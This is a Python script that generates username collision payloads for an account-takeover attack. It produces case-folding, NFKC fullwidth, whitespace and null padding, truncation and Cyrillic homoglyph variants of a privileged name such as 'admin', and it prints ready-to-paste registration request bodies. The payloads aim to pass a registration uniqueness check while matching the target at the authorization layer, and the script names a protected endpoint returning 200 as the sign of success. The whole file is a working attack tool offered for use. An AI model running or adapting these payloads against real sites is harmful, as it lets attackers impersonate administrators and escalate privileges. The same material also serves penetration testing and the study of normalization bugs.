#!/usr/bin/env python3
"""
String-comparison desync payload generator.

The meta-idea: privilege/uniqueness bugs appear whenever two layers compare
"the same" string with DIFFERENT rules. You live in the gap -- a value that is
DISTINCT to the uniqueness/registration check but IDENTICAL to the target after
the authorization layer's canonicalization.

Usage:
    python3 desync_payloads.py admin
    python3 desync_payloads.py admin --email jalil@local.com --json

Oracle reminder: these bugs grant privilege at the AUTHZ layer. Your stored
`role` will usually NOT change. Judge success ONLY by the protected endpoint
returning 200 -- never by reading the `role` field back.
"""

import argparse
import json
import unicodedata

FE = 0xFEE0  # ASCII -> Fullwidth offset for U+0021..U+007E


def fullwidth(s: str) -> str:
    return "".join(chr(ord(c) + FE) if "!" <= c <= "~" else c for c in s)


def nfkc(s: str) -> str:
    return unicodedata.normalize("NFKC", s)


def codepoints(s: str) -> str:
    return " ".join(f"U+{ord(c):04X}" for c in s)


def escaped(s: str) -> str:
    # \uXXXX form for pasting into request bodies / JSON
    return s.encode("unicode_escape").decode("ascii")


def show(label, payload, target, note=""):
    """Print a candidate with the two facts that matter."""
    raw_distinct = payload != target
    normalize_match = nfkc(payload) == nfkc(target)
    print(f"  [{label}]")
    print(f"    payload     : {payload!r}")
    print(f"    escaped     : {escaped(payload)}")
    print(f"    codepoints  : {codepoints(payload)}")
    print(f"    != target   : {raw_distinct}   (passes a raw/byte uniqueness check)")
    print(f"    NFKC==target: {normalize_match}   (authz that NFKC-normalizes sees the target)")
    if note:
        print(f"    note        : {note}")
    print()
    return payload


def build_candidates(target: str):
    """Return list of (class, label, payload, note)."""
    out = []

    # 1. CASE-FOLDING DESYNC -----------------------------------------------
    # Beats: case-sensitive uniqueness + authz doing LOWER(u)=... / ILIKE
    out.append(("case", "Capitalized", target.capitalize(),
                "works if uniqueness is case-sensitive but authz lower-cases"))
    out.append(("case", "UPPER", target.upper(),
                "same idea, all caps"))
    if len(target) > 1:
        out.append(("case", "mixed", target[0].upper() + target[1:-1] + target[-1].upper(),
                    "odd casing to dodge naive == 'Admin' blocklists"))

    # 2. NFKC NORMALIZATION DESYNC ----------------------------------------
    # Beats: raw uniqueness + authz that NFKC-normalizes first. THE clean one.
    out.append(("nfkc", "fullwidth-full", fullwidth(target),
                "every char fullwidth; collapses entirely to ASCII"))
    # single-char swaps: smaller blast radius, less likely to trip input filters
    for i, ch in enumerate(target):
        if "!" <= ch <= "~":
            swapped = target[:i] + chr(ord(ch) + FE) + target[i + 1:]
            out.append(("nfkc", f"fullwidth-pos{i}({ch})", swapped,
                        "single fullwidth char -- try these first"))
    # a couple of non-fullwidth NFKC sources for variety
    # superscript / circled forms exist for some letters; ligatures collapse too
    lig_demo = target.replace("fi", "\ufb01")  # fi ligature -> 'fi'
    if lig_demo != target:
        out.append(("nfkc", "ligature-fi", lig_demo,
                    "U+FB01 fi-ligature normalizes to 'fi'"))

    # 3. WHITESPACE / CONTROL PADDING -------------------------------------
    # Beats: authz (or DB) trims/strips; uniqueness does not
    for pad, name in [(" ", "trailing-space"), ("\t", "trailing-tab"),
                      ("\n", "trailing-newline"), ("\x00", "trailing-null")]:
        out.append(("trim", name, target + pad,
                    "works if one layer strips whitespace/control chars"))
    out.append(("trim", "leading-space", " " + target,
                "leading variant"))

    # 4. LENGTH TRUNCATION -------------------------------------------------
    # Beats: authz compares a column truncated to N chars
    out.append(("truncate", f"suffix(len={len(target)})", target + "X",
                f"works if stored/compared truncated to {len(target)} chars"))
    out.append(("truncate", "long-suffix", target + "aaaaaaaaaaaaaaaa",
                "overflow past a VARCHAR(len) cap"))

    # 5. NON-NORMALIZING HOMOGLYPHS ---------------------------------------
    # Does NOT beat NFKC authz (won't match after normalize) but DOES beat
    # naive blocklists / visual review. Different tool, different filter.
    CYR = {"a": "\u0430", "e": "\u0435", "o": "\u043e", "c": "\u0441",
           "p": "\u0440", "x": "\u0445", "y": "\u0443", "i": "\u0456"}
    homo = "".join(CYR.get(c, c) for c in target)
    if homo != target:
        out.append(("homoglyph", "cyrillic-lookalike", homo,
                    "beats blocklists/visual review; will NOT match NFKC authz"))

    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", nargs="?", default="admin",
                    help="username to collide with (default: admin)")
    ap.add_argument("--email", default="attacker@local.com")
    ap.add_argument("--password", default="Passw0rd!")
    ap.add_argument("--json", action="store_true",
                    help="also print ready-to-paste registration JSON bodies")
    args = ap.parse_args()

    target = args.target
    print("=" * 68)
    print(f"  DESYNC PAYLOADS vs target username: {target!r}")
    print(f"  NFKC(target) = {nfkc(target)!r}")
    print("=" * 68)
    print("  Test order: exact baseline -> case -> trim -> nfkc single-char")
    print("  -> nfkc full-word -> truncate -> homoglyph. One change per test.")
    print("  ORACLE: success == protected endpoint returns 200. The stored")
    print("          `role` will NOT change; do not use it to judge success.")
    print("=" * 68)
    print()

    cands = build_candidates(target)
    last_class = None
    bodies = []
    for cls, label, payload, note in cands:
        if cls != last_class:
            headers = {
                "case": "1) CASE-FOLDING DESYNC",
                "nfkc": "2) NFKC NORMALIZATION DESYNC  (the clean one)",
                "trim": "3) WHITESPACE / CONTROL PADDING",
                "truncate": "4) LENGTH TRUNCATION",
                "homoglyph": "5) NON-NORMALIZING HOMOGLYPH (blocklist bypass only)",
            }
            print("-" * 68)
            print(headers[cls])
            print("-" * 68)
            last_class = cls
        show(label, payload, target, note)
        bodies.append((cls, label, payload))

    if args.json:
        print("=" * 68)
        print("  READY-TO-PASTE REGISTRATION BODIES")
        print("=" * 68)
        for i, (cls, label, payload) in enumerate(bodies):
            body = {
                "username": payload,
                "email": f"a{i}_{args.email}",
                "password": args.password,
                "full_name": "t",
                "phone": "",
                "address": "",
            }
            # ensure_ascii=True keeps exotic chars as \uXXXX so they survive copy/paste
            print(f"# [{cls}] {label}")
            print(json.dumps(body, ensure_ascii=True))
            print()


if __name__ == "__main__":
    main()
